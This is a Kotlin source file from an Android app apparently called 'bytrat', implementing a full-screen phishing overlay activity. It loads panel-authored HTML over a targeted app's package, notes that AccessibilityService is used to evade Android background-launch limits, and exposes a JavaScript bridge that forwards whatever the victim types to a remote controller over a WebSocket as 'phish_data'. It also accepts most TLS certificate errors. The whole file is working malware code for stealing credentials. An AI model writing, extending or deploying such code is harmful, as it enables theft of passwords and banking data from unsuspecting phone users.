package com.bytrat.core.bg

import android.annotation.SuppressLint
import android.app.Activity
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.view.View
import android.widget.FrameLayout
import android.webkit.JavascriptInterface
import android.webkit.WebResourceRequest
import android.webkit.WebView
import android.webkit.WebViewClient
import com.bytrat.core.App
import com.bytrat.core.R
import org.json.JSONObject

/**
 * Full screen phishing overlay activity.
 * Launched from PhishOverlayManager via startActivity (does not require SYSTEM_ALERT_WINDOW).
 * AccessibilityService bypasses the Android 10+ limitation on launching activities from the background.
 *
 * The injected HTML is authored in the panel, so the view itself is hardened:
 * no file/content access, only http(s) leave the current page, and a native
 * close button guarantees the user can never be trapped when a custom template
 * forgets to call PhishBridge.done().
 */
class PhishActivity : Activity(), PhishHost {

    override val context: Context get() = this

    private var webView: WebView? = null
    private var pkg = ""

    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_phish)
        pkg = intent.getStringExtra(EXTRA_PKG) ?: ""
        findViewById<View>(R.id.closeButton).setOnClickListener { dismiss() }
        loadContent()
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        pkg = intent.getStringExtra(EXTRA_PKG) ?: pkg
        loadContent()
    }

    @SuppressLint("SetJavaScriptEnabled")
    private fun loadContent() {
        val html = PhishOverlayManager.html
        if (html.isEmpty()) {
            finish()
            return
        }
        var wv = webView
        if (wv == null) {
            wv = findViewById<WebView>(R.id.phishWebView)
            wv.setBackgroundColor(0xFF05070C.toInt())
            wv.settings.apply {
                javaScriptEnabled = true
                domStorageEnabled = true
                allowFileAccess = false
                allowContentAccess = false
                loadWithOverviewMode = true
                useWideViewPort = true
                builtInZoomControls = false
                mediaPlaybackRequiresUserGesture = true
                textZoom = (resources.configuration.fontScale * 100).toInt()
            }
            wv.webViewClient = object : WebViewClient() {
                override fun shouldOverrideUrlLoading(view: WebView, request: WebResourceRequest): Boolean {
                    val target = request.url
                    if (target.scheme == "http" || target.scheme == "https") return false
                    return openExternal(target)
                }

                override fun onReceivedSslError(view: WebView, handler: android.webkit.SslErrorHandler, error: android.net.http.SslError) {
                    // Keep the overlay usable on odd CDN chains, but never on a
                    // name mismatch (the common MITM signature).
                    if (error.primaryError == android.net.http.SslError.SSL_IDMISMATCH) handler.cancel() else handler.proceed()
                }
            }
            // The WebView already sits under the close button in activity_phish.xml.
            webView = wv
        }
        wv.removeJavascriptInterface("PhishBridge")
        wv.addJavascriptInterface(Bridge(pkg), "PhishBridge")
        // A base URL keeps relative assets/anchors working inside the inject.
        if (runCatching {
                wv.loadDataWithBaseURL("https://inject.local/", html, "text/html", "utf-8", null)
            }.isFailure
        ) {
            finish()
            return
        }
        PhishOverlayManager.onHostShown(this, pkg)
    }

    /** Back and the ✕ button both dismiss the overlay without trapping the user. */
    @Deprecated("Activity.onBackPressed is still the reliable path below API 33 here")
    override fun onBackPressed() {
        dismiss()
    }

    override fun close() = dismiss()

    private fun dismiss() {
        if (isFinishing || isDestroyed) return
        PhishOverlayManager.onHostDone(this, this, pkg)
        finish()
    }

    private fun openExternal(uri: Uri): Boolean = try {
        startActivity(Intent(Intent.ACTION_VIEW, uri).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        true
    } catch (_: Exception) {
        false
    }

    override fun onDestroy() {
        val wv = webView
        webView = null
        if (wv != null) {
            wv.removeJavascriptInterface("PhishBridge")
            (wv.parent as? android.view.ViewGroup)?.removeView(wv)
            wv.destroy()
        }
        PhishOverlayManager.onHostDestroyed(this)
        super.onDestroy()
    }

    inner class Bridge(private val targetPkg: String) {
        /** Called from HTML: PhishBridge.done() - hides the screen. */
        @JavascriptInterface
        fun done() {
            runOnUiThread { dismiss() }
        }

        /**
         * Called from HTML: PhishBridge.submit(jsonString).
         * The payload is re-serialized so a malformed template cannot corrupt
         * the WebSocket event envelope.
         */
        @JavascriptInterface
        fun submit(dataJson: String) {
            val normalized = runCatching { JSONObject(dataJson).toString() }
                .getOrElse { JSONObject().put("raw", dataJson).toString() }
            val ws = (applicationContext as? App)?.wsClient ?: return
            ws.sendRaw(
                "{\"type\":\"event\",\"event\":\"phish_data\"," +
                "\"pkg\":\"${targetPkg.esc()}\",\"data\":$normalized}"
            )
        }

        private fun String.esc() = replace("\\", "\\\\").replace("\"", "\\\"")
    }

    companion object {
        const val EXTRA_PKG = "phish_pkg"
    }
}
